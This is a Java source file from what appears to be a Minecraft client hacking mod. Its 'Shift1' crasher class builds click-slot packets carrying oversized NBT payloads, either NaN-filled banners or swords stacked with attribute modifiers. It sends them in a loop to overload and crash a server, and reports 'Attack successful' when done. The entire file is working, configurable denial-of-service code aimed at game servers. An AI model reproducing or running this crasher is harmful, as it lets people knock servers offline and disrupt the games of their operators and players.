package us.whitedev.crashers.impl;

import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.List;
import java.util.Locale;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.stream.IntStream;

public class Shift1 implements Crasher {
    private static final String METHOD_NAME = "Shift1";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int size = Integer.parseInt(args[3]);
        String type = args[4].toLowerCase(Locale.ROOT);
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);
        for (int i = 0; i < packets; i++) PacketHelper.send(getWClickPacket(size, type));
        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private ClickSlotC2SPacket getWClickPacket(int size, String type) {
        if (type.equals("overload")) {
            NbtCompound rootTag = new NbtCompound();
            for (int i = 0; i < size; ++i) rootTag.putDouble(String.valueOf(i), Double.NaN);
            ItemStack itemstack = new ItemStack(Items.PURPLE_BANNER);
            itemstack.setNbt(rootTag);
            return new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, itemstack, new Int2ObjectOpenHashMap<>());
        }
        NbtCompound tagCompound = new NbtCompound();
        NbtList attributeList = new NbtList();
        AtomicInteger operation = new AtomicInteger(0);
        IntStream.range(0, size).forEachOrdered(i -> {
            NbtCompound attribute = new NbtCompound();
            attribute.putInt("UUIDLeast", 0);
            attribute.putInt("UUIDMost", 0);
            attribute.putString("AttributeName", "generic.maxHealth");
            attribute.putString("Name", "x");
            attribute.putInt("Amount", 1);
            if (operation.get() > 2) operation.set(0);
            attribute.putInt("Operation", operation.get());
            operation.getAndAdd(1);
            attributeList.add(attribute);
        });
        tagCompound.put("AttributeModifiers", attributeList);
        ItemStack itemstack = new ItemStack(Items.DIAMOND_SWORD);
        itemstack.setNbt(tagCompound);
        return new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, itemstack, new Int2ObjectOpenHashMap<>());
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[100], size[100], type[default]"; }
    @Override public String getDescription() { return "Overload Crasher"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("Size", OptionType.INTEGER),
            new OptionUtil("Type", OptionType.LIST, new String[]{"Default","Overload"})
        );
    }
}
